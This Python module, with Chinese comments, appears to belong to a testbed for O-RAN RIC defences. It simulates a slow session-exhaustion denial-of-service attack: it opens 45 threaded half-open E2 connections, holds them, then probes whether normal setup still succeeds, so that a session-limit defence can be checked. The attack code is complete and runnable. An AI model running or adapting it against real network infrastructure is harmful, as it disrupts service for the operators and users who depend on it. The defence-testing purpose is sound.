# XApp/XApp_SlowExhaust.py
"""
慢速 Session 耗盡攻擊 (Slow Session Exhaustion) 模擬模組

攻擊邏輯：
  建立大量 TCP 連線，僅送出 E2SetupRequest 後即停滯，
  不完成 Subscription 等後續協議步驟，以耗盡 RIC / 攔截器 Session 資源。

延伸版本 (v1.1) — 不修改 v1.0 既有元件
"""

import socket
import json
import time
import logging
import threading

from e2_transport import connect_with_retry, INTERCEPTOR_HOST, INTERCEPTOR_PORT

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [XApp-SlowExhaust] %(message)s"
)

# 同時維持的半開 Session 數量（須 > DefenseExtensions MAX=40 才觸發 session_limit）
SLOW_CONN_COUNT = 45
# 每條連線建立間隔（秒），模擬「慢速」建立
SLOW_CONN_INTERVAL = 0.15
# 連線維持時間（秒），觀察資源佔用
HOLD_DURATION_SECONDS = 20


def _slow_session_worker(conn_id: int, results: list):
    """
    單一慢速 Session：僅送 Setup 後保持連線不關閉

    Args:
        conn_id: 連線編號
        results: 共享結果列表，記錄 (conn_id, setup_ok, held, session_limited)
    """
    sock = None
    setup_ok = False
    session_limited = False
    try:
        sock = connect_with_retry(INTERCEPTOR_HOST, INTERCEPTOR_PORT, retries=3, delay=0.5)
        setup_msg = {
            "msg_type": "E2SetupRequest",
            "src": f"slow_exhaust_{conn_id:03d}",
            "dst": "ric",
            "payload": {"gnb_id": f"slow-gnb-{conn_id:03d}"},
            "timestamp": time.time(),
        }
        sock.sendall(json.dumps(setup_msg).encode())
        raw = sock.recv(4096)
        if raw:
            resp = json.loads(raw)
            msg_type = resp.get("msg_type", "?")
            reason = resp.get("payload", {}).get("reason", "")
            setup_ok = msg_type == "E2SetupResponse"
            session_limited = (
                msg_type == "Blocked"
                and reason == "session_limit_exceeded"
            )
            tag = "SESSION_LIMIT" if session_limited else msg_type
            logging.info(
                f"  [conn-{conn_id:03d}] Setup → {tag} "
                f"(holding, no Subscription)"
            )
        else:
            logging.warning(f"  [conn-{conn_id:03d}] empty Setup response")

        if session_limited:
            results.append((conn_id, False, False, True))
            return

        # 停滯：不送 Subscription / Indication，佔用 Session
        time.sleep(HOLD_DURATION_SECONDS)
        results.append((conn_id, setup_ok, True, False))

    except Exception as e:
        logging.error(f"  [conn-{conn_id:03d}] error: {e}")
        results.append((conn_id, setup_ok, False, session_limited))
    finally:
        if sock:
            try:
                sock.close()
            except OSError:
                pass


def attack_slow_exhaust():
    """
    慢速耗盡攻擊主流程

    以多執行緒逐步建立連線，模擬 Low-and-Slow 資源耗盡。
    """
    logging.info("=" * 50)
    logging.info(
        f"[ATTACK-4] Slow Session Exhaustion: "
        f"{SLOW_CONN_COUNT} conns, hold {HOLD_DURATION_SECONDS}s each"
    )
    logging.info("=" * 50)

    results: list = []
    threads: list[threading.Thread] = []

    logging.info(f"  開始建立 {SLOW_CONN_COUNT} 條半開 Session ...")
    for i in range(SLOW_CONN_COUNT):
        t = threading.Thread(
            target=_slow_session_worker,
            args=(i, results),
            daemon=True,
        )
        threads.append(t)
        t.start()
        time.sleep(SLOW_CONN_INTERVAL)

    for t in threads:
        t.join(timeout=HOLD_DURATION_SECONDS + 30)

    setup_ok = sum(1 for r in results if len(r) > 1 and r[1])
    held = sum(1 for r in results if len(r) > 2 and r[2])
    limited = sum(1 for r in results if len(r) > 3 and r[3])
    logging.info(
        f"[ATTACK-4] Slow Exhaust done — "
        f"completed={len(results)}/{SLOW_CONN_COUNT}, "
        f"setup_ok={setup_ok}, held={held}, session_limit_blocked={limited}"
    )
    if limited == 0:
        logging.warning(
            "  未觀察到 session_limit：請確認 ENABLE_V11_DEFENSE=1 且連線數 > 40"
        )


def probe_after_exhaust():
    """
    耗盡後探測：嘗試建立一條正常連線，觀察是否受影響
    """
    logging.info("=" * 50)
    logging.info("[PROBE] Post-exhaustion connectivity check")
    logging.info("=" * 50)
    try:
        with connect_with_retry(INTERCEPTOR_HOST, INTERCEPTOR_PORT, retries=3, delay=1.0) as s:
            msg = {
                "msg_type": "E2SetupRequest",
                "src": "post_exhaust_probe",
                "dst": "ric",
                "payload": {"gnb_id": "probe-after-exhaust"},
                "timestamp": time.time(),
            }
            s.sendall(json.dumps(msg).encode())
            raw = s.recv(4096)
            if raw:
                resp = json.loads(raw)
                ok = resp.get("msg_type") == "E2SetupResponse"
                logging.info(f"  Post-exhaust Setup: {'OK' if ok else 'FAILED'} — {resp.get('msg_type')}")
            else:
                logging.warning("  Post-exhaust Setup: no response (possible resource exhaustion)")
    except Exception as e:
        logging.error(f"  Post-exhaust probe failed: {e}")


def run():
    logging.info("Slow Session Exhaustion v1.1 — starting")
    attack_slow_exhaust()
    time.sleep(2)
    probe_after_exhaust()
    logging.info("Slow Exhaust Attack ended")


if __name__ == "__main__":
    run()
